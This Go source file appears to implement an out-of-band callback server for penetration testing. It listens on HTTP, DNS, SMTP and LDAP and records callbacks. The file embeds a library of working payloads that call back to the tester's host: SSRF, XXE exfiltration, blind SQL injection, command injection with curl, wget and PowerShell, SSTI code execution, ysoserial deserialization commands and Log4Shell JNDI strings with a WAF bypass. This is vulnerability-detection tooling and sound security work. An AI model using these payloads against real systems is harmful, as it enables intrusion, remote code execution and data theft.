package oob

import (
	"crypto/rand"
	"encoding/csv"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"strings"
	"sync"
	"time"
)

type MultiProto string

const (
	MultiProtoHTTP MultiProto = "http"
	MultiProtoDNS  MultiProto = "dns"
	MultiProtoSMTP MultiProto = "smtp"
	MultiProtoLDAP MultiProto = "ldap"
	MultiProtoFTP  MultiProto = "ftp"
	MultiProtoRMI  MultiProto = "rmi"
)

type MultiOOBConfig struct {
	ListenAddr      string        `json:"listen_addr"`
	Domain          string        `json:"domain"`
	HTTPPort        int           `json:"http_port"`
	HTTPSPort       int           `json:"https_port"`
	DNSPort         int           `json:"dns_port"`
	SMTPPort        int           `json:"smtp_port"`
	LDAPPort        int           `json:"ldap_port"`
	TLSCert         string        `json:"tls_cert"`
	TLSKey          string        `json:"tls_key"`
	ExternalURL     string        `json:"external_url"`
	TokenLength     int           `json:"token_length"`
	PollingInterval time.Duration `json:"polling_interval"`
}

type MultiInteraction struct {
	ID           string                 `json:"id"`
	Tag          string                 `json:"tag"`
	Type         MultiProto        `json:"type"`
	Timestamp    time.Time              `json:"timestamp"`
	SourceIP     string                 `json:"source_ip"`
	SourcePort   int                    `json:"source_port"`
	RawData      []byte                 `json:"raw_data"`
	ProtocolData map[string]interface{} `json:"protocol_data"`
}

type MultiInteractionFilter struct {
	Tag       string          `json:"tag"`
	Type      MultiProto `json:"type"`
	SourceIP  string          `json:"source_ip"`
	TimeRange [2]time.Time    `json:"time_range"`
	HasData   *bool           `json:"has_data"`
}

type MultiOOBPayload struct {
	Name            string `json:"name"`
	VulnType        string `json:"vuln_type"`
	PayloadTemplate string `json:"payload_template"`
	Description     string `json:"description"`
	MitreID         string `json:"mitre_id"`
	ExampleUsage    string `json:"example_usage"`
}

type MultiOOBStats struct {
	TotalInteractions int                    `json:"total_interactions"`
	ByType            map[MultiProto]int `json:"by_type"`
	ByTag             map[string]int          `json:"by_tag"`
	UniqueSourceIPs   int                    `json:"unique_source_ips"`
	ActiveTags        int                    `json:"active_tags"`
	Uptime            time.Duration          `json:"uptime"`
}

type MultiOOBServer struct {
	config       MultiOOBConfig
	interactions []MultiInteraction
	mu           sync.RWMutex
	running      bool
	startTime    time.Time
	httpServer   *http.Server
	dnsListener  net.PacketConn
	smtpListener net.Listener
	ldapListener net.Listener
	stopCh       chan struct{}
	payloads     map[string][]MultiOOBPayload
}

func NewMultiOOBServer() *MultiOOBServer {
	s := &MultiOOBServer{
		interactions: make([]MultiInteraction, 0),
		stopCh:       make(chan struct{}),
		payloads:     make(map[string][]MultiOOBPayload),
	}
	s.initPayloads()
	return s
}

func (s *MultiOOBServer) Start(config MultiOOBConfig) error {
	s.mu.Lock()
	defer s.mu.Unlock()

	if s.running {
		return fmt.Errorf("OOB server already running")
	}

	if config.TokenLength == 0 {
		config.TokenLength = 16
	}
	if config.HTTPPort == 0 {
		config.HTTPPort = 8880
	}
	if config.DNSPort == 0 {
		config.DNSPort = 5353
	}
	if config.SMTPPort == 0 {
		config.SMTPPort = 2525
	}
	if config.LDAPPort == 0 {
		config.LDAPPort = 3890
	}
	if config.PollingInterval == 0 {
		config.PollingInterval = 5 * time.Second
	}
	if config.ExternalURL == "" {
		config.ExternalURL = fmt.Sprintf("http://%s:%d", config.ListenAddr, config.HTTPPort)
	}

	s.config = config
	s.startTime = time.Now()

	mux := http.NewServeMux()
	mux.HandleFunc("/", s.handleHTTP)
	s.httpServer = &http.Server{
		Addr:    fmt.Sprintf("%s:%d", config.ListenAddr, config.HTTPPort),
		Handler: mux,
	}

	go func() {
		_ = s.httpServer.ListenAndServe()
	}()

	if config.DNSPort > 0 {
		go s.startDNSListener()
	}
	if config.SMTPPort > 0 {
		go s.startSMTPListener()
	}
	if config.LDAPPort > 0 {
		go s.startLDAPListener()
	}

	s.running = true
	return nil
}

func (s *MultiOOBServer) Stop() error {
	s.mu.Lock()
	defer s.mu.Unlock()

	if !s.running {
		return fmt.Errorf("OOB server not running")
	}

	close(s.stopCh)

	if s.httpServer != nil {
		_ = s.httpServer.Close()
	}
	if s.dnsListener != nil {
		_ = s.dnsListener.Close()
	}
	if s.smtpListener != nil {
		_ = s.smtpListener.Close()
	}
	if s.ldapListener != nil {
		_ = s.ldapListener.Close()
	}

	s.running = false
	s.stopCh = make(chan struct{})
	return nil
}

func (s *MultiOOBServer) GenerateURL(tag string) string {
	token := s.generateToken()
	return fmt.Sprintf("%s/%s/%s", s.config.ExternalURL, tag, token)
}

func (s *MultiOOBServer) GenerateDNS(tag string) string {
	token := s.generateToken()
	if s.config.Domain != "" {
		return fmt.Sprintf("%s.%s.%s", token, tag, s.config.Domain)
	}
	return fmt.Sprintf("%s.%s.oob.local", token, tag)
}

func (s *MultiOOBServer) GenerateSMTP(tag string) string {
	token := s.generateToken()
	if s.config.Domain != "" {
		return fmt.Sprintf("%s-%s@%s", tag, token, s.config.Domain)
	}
	return fmt.Sprintf("%s-%s@oob.local", tag, token)
}

func (s *MultiOOBServer) GenerateLDAP(tag string) string {
	token := s.generateToken()
	if s.config.Domain != "" {
		return fmt.Sprintf("ldap://%s:%d/%s/%s", s.config.Domain, s.config.LDAPPort, tag, token)
	}
	return fmt.Sprintf("ldap://%s:%d/%s/%s", s.config.ListenAddr, s.config.LDAPPort, tag, token)
}

func (s *MultiOOBServer) CheckInteractions(tag string) []MultiInteraction {
	s.mu.RLock()
	defer s.mu.RUnlock()

	var result []MultiInteraction
	for _, ix := range s.interactions {
		if ix.Tag == tag {
			result = append(result, ix)
		}
	}
	return result
}

func (s *MultiOOBServer) WaitForInteraction(tag string, timeout time.Duration) (*MultiInteraction, error) {
	deadline := time.After(timeout)
	ticker := time.NewTicker(s.config.PollingInterval)
	defer ticker.Stop()

	for {
		select {
		case <-deadline:
			return nil, fmt.Errorf("timeout waiting for interaction on tag %q", tag)
		case <-ticker.C:
			if ixs := s.CheckInteractions(tag); len(ixs) > 0 {
				return &ixs[len(ixs)-1], nil
			}
		}
	}
}

func (s *MultiOOBServer) ListInteractions(filter MultiInteractionFilter) []MultiInteraction {
	s.mu.RLock()
	defer s.mu.RUnlock()

	var result []MultiInteraction
	for _, ix := range s.interactions {
		if filter.Tag != "" && ix.Tag != filter.Tag {
			continue
		}
		if filter.Type != "" && ix.Type != filter.Type {
			continue
		}
		if filter.SourceIP != "" && ix.SourceIP != filter.SourceIP {
			continue
		}
		if !filter.TimeRange[0].IsZero() && ix.Timestamp.Before(filter.TimeRange[0]) {
			continue
		}
		if !filter.TimeRange[1].IsZero() && ix.Timestamp.After(filter.TimeRange[1]) {
			continue
		}
		if filter.HasData != nil {
			has := len(ix.RawData) > 0
			if *filter.HasData != has {
				continue
			}
		}
		result = append(result, ix)
	}
	return result
}

func (s *MultiOOBServer) GetPayloads(vulnType string) []MultiOOBPayload {
	if p, ok := s.payloads[vulnType]; ok {
		return p
	}
	return nil
}

func (s *MultiOOBServer) GeneratePayload(vulnType string, callbackURL string) string {
	payloads := s.GetPayloads(vulnType)
	if len(payloads) == 0 {
		return ""
	}
	tmpl := payloads[0].PayloadTemplate
	tmpl = strings.ReplaceAll(tmpl, "{oob_url}", callbackURL)
	tmpl = strings.ReplaceAll(tmpl, "{oob_dns}", s.config.Domain)
	tmpl = strings.ReplaceAll(tmpl, "{tag}", s.generateToken())
	return tmpl
}

func (s *MultiOOBServer) GetStats() *MultiOOBStats {
	s.mu.RLock()
	defer s.mu.RUnlock()

	stats := &MultiOOBStats{
		TotalInteractions: len(s.interactions),
		ByType:            make(map[MultiProto]int),
		ByTag:             make(map[string]int),
	}

	uniqueIPs := make(map[string]struct{})
	for _, ix := range s.interactions {
		stats.ByType[ix.Type]++
		stats.ByTag[ix.Tag]++
		uniqueIPs[ix.SourceIP] = struct{}{}
	}
	stats.UniqueSourceIPs = len(uniqueIPs)
	stats.ActiveTags = len(stats.ByTag)
	if s.running {
		stats.Uptime = time.Since(s.startTime)
	}
	return stats
}

func (s *MultiOOBServer) PurgeOld(before time.Time) int {
	s.mu.Lock()
	defer s.mu.Unlock()

	kept := make([]MultiInteraction, 0)
	purged := 0
	for _, ix := range s.interactions {
		if ix.Timestamp.Before(before) {
			purged++
		} else {
			kept = append(kept, ix)
		}
	}
	s.interactions = kept
	return purged
}

func (s *MultiOOBServer) ExportInteractions(format string) ([]byte, error) {
	s.mu.RLock()
	defer s.mu.RUnlock()

	switch format {
	case "json":
		return json.MarshalIndent(s.interactions, "", "  ")
	case "csv":
		var buf strings.Builder
		w := csv.NewWriter(&buf)
		_ = w.Write([]string{"id", "tag", "type", "timestamp", "source_ip", "source_port"})
		for _, ix := range s.interactions {
			_ = w.Write([]string{
				ix.ID,
				ix.Tag,
				string(ix.Type),
				ix.Timestamp.Format(time.RFC3339),
				ix.SourceIP,
				fmt.Sprintf("%d", ix.SourcePort),
			})
		}
		w.Flush()
		return []byte(buf.String()), nil
	default:
		return nil, fmt.Errorf("unsupported format: %s (use json or csv)", format)
	}
}

func (s *MultiOOBServer) recordInteraction(tag string, itype MultiProto, sourceIP string, sourcePort int, raw []byte, protoData map[string]interface{}) {
	s.mu.Lock()
	defer s.mu.Unlock()

	ix := MultiInteraction{
		ID:           s.generateToken(),
		Tag:          tag,
		Type:         itype,
		Timestamp:    time.Now(),
		SourceIP:     sourceIP,
		SourcePort:   sourcePort,
		RawData:      raw,
		ProtocolData: protoData,
	}
	s.interactions = append(s.interactions, ix)
}

func (s *MultiOOBServer) handleHTTP(w http.ResponseWriter, r *http.Request) {
	parts := strings.SplitN(strings.TrimPrefix(r.URL.Path, "/"), "/", 3)
	tag := "unknown"
	if len(parts) >= 1 && parts[0] != "" {
		tag = parts[0]
	}

	host, _, _ := net.SplitHostPort(r.RemoteAddr)
	protoData := map[string]interface{}{
		"method":  r.Method,
		"path":    r.URL.Path,
		"headers": flattenHeaders(r.Header),
		"query":   r.URL.RawQuery,
		"host":    r.Host,
	}

	s.recordInteraction(tag, MultiProtoHTTP, host, 0, nil, protoData)
	w.WriteHeader(http.StatusOK)
	_, _ = w.Write([]byte("ok"))
}

func (s *MultiOOBServer) startDNSListener() {
	addr := fmt.Sprintf("%s:%d", s.config.ListenAddr, s.config.DNSPort)
	conn, err := net.ListenPacket("udp", addr)
	if err != nil {
		return
	}
	s.mu.Lock()
	s.dnsListener = conn
	s.mu.Unlock()

	buf := make([]byte, 512)
	for {
		select {
		case <-s.stopCh:
			return
		default:
		}
		_ = conn.SetReadDeadline(time.Now().Add(1 * time.Second))
		n, remoteAddr, err := conn.ReadFrom(buf)
		if err != nil {
			continue
		}
		raw := make([]byte, n)
		copy(raw, buf[:n])

		queryName := parseDNSQueryName(raw)
		tag := extractTagFromDNS(queryName, s.config.Domain)
		host, portStr, _ := net.SplitHostPort(remoteAddr.String())
		port := 0
		fmt.Sscanf(portStr, "%d", &port)

		protoData := map[string]interface{}{
			"query_name": queryName,
			"query_type": "A",
		}
		s.recordInteraction(tag, MultiProtoDNS, host, port, raw, protoData)
	}
}

func (s *MultiOOBServer) startSMTPListener() {
	addr := fmt.Sprintf("%s:%d", s.config.ListenAddr, s.config.SMTPPort)
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return
	}
	s.mu.Lock()
	s.smtpListener = ln
	s.mu.Unlock()

	for {
		select {
		case <-s.stopCh:
			return
		default:
		}
		conn, err := ln.Accept()
		if err != nil {
			continue
		}
		go s.handleSMTP(conn)
	}
}

func (s *MultiOOBServer) handleSMTP(conn net.Conn) {
	defer conn.Close()

	host, portStr, _ := net.SplitHostPort(conn.RemoteAddr().String())
	port := 0
	fmt.Sscanf(portStr, "%d", &port)

	_, _ = conn.Write([]byte("220 oob ESMTP\r\n"))

	buf := make([]byte, 4096)
	n, err := conn.Read(buf)
	if err != nil {
		return
	}
	raw := make([]byte, n)
	copy(raw, buf[:n])

	protoData := map[string]interface{}{
		"banner_response": string(raw),
	}
	s.recordInteraction("smtp", MultiProtoSMTP, host, port, raw, protoData)
}

func (s *MultiOOBServer) startLDAPListener() {
	addr := fmt.Sprintf("%s:%d", s.config.ListenAddr, s.config.LDAPPort)
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return
	}
	s.mu.Lock()
	s.ldapListener = ln
	s.mu.Unlock()

	for {
		select {
		case <-s.stopCh:
			return
		default:
		}
		conn, err := ln.Accept()
		if err != nil {
			continue
		}
		go s.handleLDAP(conn)
	}
}

func (s *MultiOOBServer) handleLDAP(conn net.Conn) {
	defer conn.Close()

	host, portStr, _ := net.SplitHostPort(conn.RemoteAddr().String())
	port := 0
	fmt.Sscanf(portStr, "%d", &port)

	buf := make([]byte, 4096)
	n, err := conn.Read(buf)
	if err != nil {
		return
	}
	raw := make([]byte, n)
	copy(raw, buf[:n])

	protoData := map[string]interface{}{
		"raw_hex": hex.EncodeToString(raw),
	}
	s.recordInteraction("ldap", MultiProtoLDAP, host, port, raw, protoData)
}

func (s *MultiOOBServer) generateToken() string {
	length := s.config.TokenLength
	if length == 0 {
		length = 16
	}
	b := make([]byte, length)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)[:length]
}

func (s *MultiOOBServer) initPayloads() {
	s.payloads["ssrf"] = []MultiOOBPayload{
		{Name: "HTTP SSRF", VulnType: "ssrf", PayloadTemplate: "http://{oob_url}/ssrf/{tag}", Description: "Basic HTTP SSRF callback", MitreID: "T1190", ExampleUsage: "url=http://oob-server/ssrf/test1"},
		{Name: "HTTPS SSRF", VulnType: "ssrf", PayloadTemplate: "https://{oob_url}/ssrf/{tag}", Description: "HTTPS SSRF callback", MitreID: "T1190", ExampleUsage: "url=https://oob-server/ssrf/test1"},
		{Name: "DNS SSRF", VulnType: "ssrf", PayloadTemplate: "http://{tag}.ssrf.{oob_dns}/", Description: "DNS-based SSRF detection", MitreID: "T1190", ExampleUsage: "url=http://test1.ssrf.oob.example.com/"},
		{Name: "Gopher SSRF", VulnType: "ssrf", PayloadTemplate: "gopher://{oob_dns}:70/_GET%20/{tag}", Description: "Gopher protocol SSRF", MitreID: "T1190", ExampleUsage: "For internal service interaction"},
		{Name: "File SSRF", VulnType: "ssrf", PayloadTemplate: "file:///etc/passwd", Description: "Local file read via SSRF", MitreID: "T1190", ExampleUsage: "url=file:///etc/passwd"},
	}

	s.payloads["xxe"] = []MultiOOBPayload{
		{Name: "XXE HTTP", VulnType: "xxe", PayloadTemplate: "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://{oob_url}/xxe/{tag}\">]><root>&xxe;</root>", Description: "XXE with HTTP callback", MitreID: "T1059", ExampleUsage: "Inject into XML body"},
		{Name: "XXE DNS", VulnType: "xxe", PayloadTemplate: "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://{tag}.xxe.{oob_dns}/\">]><root>&xxe;</root>", Description: "XXE with DNS callback", MitreID: "T1059", ExampleUsage: "Inject into XML body"},
		{Name: "XXE Parameter Entity", VulnType: "xxe", PayloadTemplate: "<!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"http://{oob_url}/xxe/{tag}\">%xxe;]>", Description: "XXE via parameter entity for blind XXE", MitreID: "T1059", ExampleUsage: "Blind XXE exfiltration"},
		{Name: "XXE FTP Exfil", VulnType: "xxe", PayloadTemplate: "<!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"http://{oob_url}/xxe-dtd/{tag}\">%xxe;%eval;%exfil;]>", Description: "XXE via FTP exfiltration", MitreID: "T1059", ExampleUsage: "Multi-stage XXE exfiltration"},
	}

	s.payloads["blind_sqli"] = []MultiOOBPayload{
		{Name: "MSSQL xp_dirtree", VulnType: "blind_sqli", PayloadTemplate: "'; EXEC master..xp_dirtree '\\\\{oob_dns}\\{tag}\\a'--", Description: "MSSQL OOB via xp_dirtree UNC path", MitreID: "T1190", ExampleUsage: "id=1'; EXEC master..xp_dirtree ..."},
		{Name: "MSSQL xp_fileexist", VulnType: "blind_sqli", PayloadTemplate: "'; EXEC master..xp_fileexist '\\\\{oob_dns}\\{tag}'--", Description: "MSSQL OOB via xp_fileexist", MitreID: "T1190", ExampleUsage: "id=1'; EXEC master..xp_fileexist ..."},
		{Name: "MySQL LOAD_FILE", VulnType: "blind_sqli", PayloadTemplate: "' UNION SELECT LOAD_FILE('\\\\\\\\{oob_dns}\\\\{tag}')-- -", Description: "MySQL OOB via LOAD_FILE UNC", MitreID: "T1190", ExampleUsage: "Windows MySQL only"},
		{Name: "Oracle UTL_HTTP", VulnType: "blind_sqli", PayloadTemplate: "' || UTL_HTTP.REQUEST('http://{oob_url}/sqli/{tag}')-- ", Description: "Oracle OOB via UTL_HTTP", MitreID: "T1190", ExampleUsage: "Oracle DB with network access"},
		{Name: "PostgreSQL COPY", VulnType: "blind_sqli", PayloadTemplate: "'; COPY (SELECT '') TO PROGRAM 'curl http://{oob_url}/sqli/{tag}'--", Description: "PostgreSQL OOB via COPY TO PROGRAM", MitreID: "T1190", ExampleUsage: "Requires superuser on PostgreSQL"},
	}

	s.payloads["blind_xss"] = []MultiOOBPayload{
		{Name: "IMG tag", VulnType: "blind_xss", PayloadTemplate: "<img src=http://{oob_url}/xss/{tag}>", Description: "Blind XSS via IMG tag", MitreID: "T1059.007", ExampleUsage: "Inject into stored fields"},
		{Name: "Script tag", VulnType: "blind_xss", PayloadTemplate: "<script src=http://{oob_url}/xss/{tag}></script>", Description: "Blind XSS via script tag", MitreID: "T1059.007", ExampleUsage: "Inject into admin-rendered fields"},
		{Name: "SVG onload", VulnType: "blind_xss", PayloadTemplate: "<svg onload=fetch('http://{oob_url}/xss/{tag}')>", Description: "Blind XSS via SVG onload", MitreID: "T1059.007", ExampleUsage: "SVG-based blind XSS"},
	}

	s.payloads["blind_command_injection"] = []MultiOOBPayload{
		{Name: "Curl callback", VulnType: "blind_command_injection", PayloadTemplate: "; curl http://{oob_url}/cmd/{tag} #", Description: "Command injection with curl callback", MitreID: "T1059.004", ExampleUsage: "cmd=ping; curl http://..."},
		{Name: "Wget callback", VulnType: "blind_command_injection", PayloadTemplate: "; wget http://{oob_url}/cmd/{tag} #", Description: "Command injection with wget callback", MitreID: "T1059.004", ExampleUsage: "cmd=ping; wget http://..."},
		{Name: "DNS nslookup", VulnType: "blind_command_injection", PayloadTemplate: "; nslookup {tag}.cmd.{oob_dns} #", Description: "Command injection with DNS callback", MitreID: "T1059.004", ExampleUsage: "cmd=ping; nslookup ..."},
		{Name: "PowerShell callback", VulnType: "blind_command_injection", PayloadTemplate: "& powershell -c \"Invoke-WebRequest http://{oob_url}/cmd/{tag}\"", Description: "Windows command injection via PowerShell", MitreID: "T1059.001", ExampleUsage: "Windows targets"},
	}

	s.payloads["ssti"] = []MultiOOBPayload{
		{Name: "Jinja2 SSTI", VulnType: "ssti", PayloadTemplate: "{{config.__class__.__init__.__globals__['os'].popen('curl http://{oob_url}/ssti/{tag}').read()}}", Description: "Jinja2 SSTI with OOB callback", MitreID: "T1059", ExampleUsage: "Python/Flask apps"},
		{Name: "Twig SSTI", VulnType: "ssti", PayloadTemplate: "{{['curl http://{oob_url}/ssti/{tag}']|filter('system')}}", Description: "Twig SSTI with OOB callback", MitreID: "T1059", ExampleUsage: "PHP/Symfony apps"},
		{Name: "FreeMarker SSTI", VulnType: "ssti", PayloadTemplate: "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"curl http://{oob_url}/ssti/{tag}\")}", Description: "FreeMarker SSTI with OOB", MitreID: "T1059", ExampleUsage: "Java apps"},
	}

	s.payloads["deserialization"] = []MultiOOBPayload{
		{Name: "Java DNS lookup", VulnType: "deserialization", PayloadTemplate: "java -jar ysoserial.jar URLDNS http://{tag}.deser.{oob_dns}", Description: "Java deserialization DNS callback via ysoserial URLDNS", MitreID: "T1190", ExampleUsage: "Java apps with known gadget chains"},
		{Name: ".NET TypeConfuseDelegate", VulnType: "deserialization", PayloadTemplate: "ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c \"nslookup {tag}.deser.{oob_dns}\"", Description: ".NET deserialization OOB callback", MitreID: "T1190", ExampleUsage: ".NET apps with BinaryFormatter"},
		{Name: "PHP Guzzle", VulnType: "deserialization", PayloadTemplate: "phpggc Guzzle/RCE1 system \"curl http://{oob_url}/deser/{tag}\"", Description: "PHP deserialization OOB via Guzzle gadget chain", MitreID: "T1190", ExampleUsage: "PHP apps with Guzzle dependency"},
	}

	s.payloads["log4shell"] = []MultiOOBPayload{
		{Name: "JNDI LDAP", VulnType: "log4shell", PayloadTemplate: "${jndi:ldap://{oob_dns}/{tag}}", Description: "Log4Shell JNDI LDAP callback", MitreID: "T1190", ExampleUsage: "Any logged user input in Log4j"},
		{Name: "JNDI DNS", VulnType: "log4shell", PayloadTemplate: "${jndi:dns://{oob_dns}/{tag}}", Description: "Log4Shell JNDI DNS callback", MitreID: "T1190", ExampleUsage: "DNS-only detection"},
		{Name: "JNDI RMI", VulnType: "log4shell", PayloadTemplate: "${jndi:rmi://{oob_dns}:{tag}}", Description: "Log4Shell JNDI RMI callback", MitreID: "T1190", ExampleUsage: "RMI-based detection"},
		{Name: "JNDI bypass", VulnType: "log4shell", PayloadTemplate: "${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://{oob_dns}/{tag}}", Description: "Log4Shell with WAF bypass", MitreID: "T1190", ExampleUsage: "When WAF blocks ${jndi:"},
	}

	s.payloads["dns_rebinding"] = []MultiOOBPayload{
		{Name: "DNS Rebinding", VulnType: "dns_rebinding", PayloadTemplate: "http://{tag}.rebind.{oob_dns}/", Description: "DNS rebinding attack — DNS server alternates between public and internal IP", MitreID: "T1557", ExampleUsage: "Bypass SSRF IP restrictions"},
	}

	s.payloads["blind_ldap_injection"] = []MultiOOBPayload{
		{Name: "LDAP injection OOB", VulnType: "blind_ldap_injection", PayloadTemplate: "*)(objectClass=*))%00(&(url=http://{oob_url}/ldapi/{tag}", Description: "LDAP injection with OOB callback", MitreID: "T1190", ExampleUsage: "LDAP query parameters"},
	}

	s.payloads["blind_xpath_injection"] = []MultiOOBPayload{
		{Name: "XPath injection OOB", VulnType: "blind_xpath_injection", PayloadTemplate: "' or doc('http://{oob_url}/xpath/{tag}')='", Description: "XPath injection with doc() OOB", MitreID: "T1190", ExampleUsage: "XPath 2.0+ with doc() function"},
	}

	s.payloads["header_injection"] = []MultiOOBPayload{
		{Name: "Host header injection", VulnType: "header_injection", PayloadTemplate: "{oob_url}/header/{tag}", Description: "Host header injection — set Host header to OOB URL", MitreID: "T1190", ExampleUsage: "Host: oob-server.example.com"},
	}

	s.payloads["open_redirect_to_oob"] = []MultiOOBPayload{
		{Name: "Open redirect OOB", VulnType: "open_redirect_to_oob", PayloadTemplate: "http://{oob_url}/redirect/{tag}", Description: "Open redirect to OOB server", MitreID: "T1190", ExampleUsage: "redirect_url=http://oob-server/redirect/test"},
	}
}

func flattenHeaders(h http.Header) map[string]string {
	flat := make(map[string]string, len(h))
	for k, v := range h {
		flat[k] = strings.Join(v, ", ")
	}
	return flat
}

func parseDNSQueryName(raw []byte) string {
	if len(raw) < 13 {
		return ""
	}
	var name strings.Builder
	pos := 12
	for pos < len(raw) {
		length := int(raw[pos])
		if length == 0 {
			break
		}
		pos++
		if pos+length > len(raw) {
			break
		}
		if name.Len() > 0 {
			name.WriteByte('.')
		}
		name.Write(raw[pos : pos+length])
		pos += length
	}
	return name.String()
}

func extractTagFromDNS(queryName, domain string) string {
	queryName = strings.TrimSuffix(queryName, ".")
	if domain != "" {
		queryName = strings.TrimSuffix(queryName, "."+domain)
	}
	parts := strings.Split(queryName, ".")
	if len(parts) >= 2 {
		return parts[len(parts)-1]
	}
	if len(parts) == 1 {
		return parts[0]
	}
	return "unknown"
}
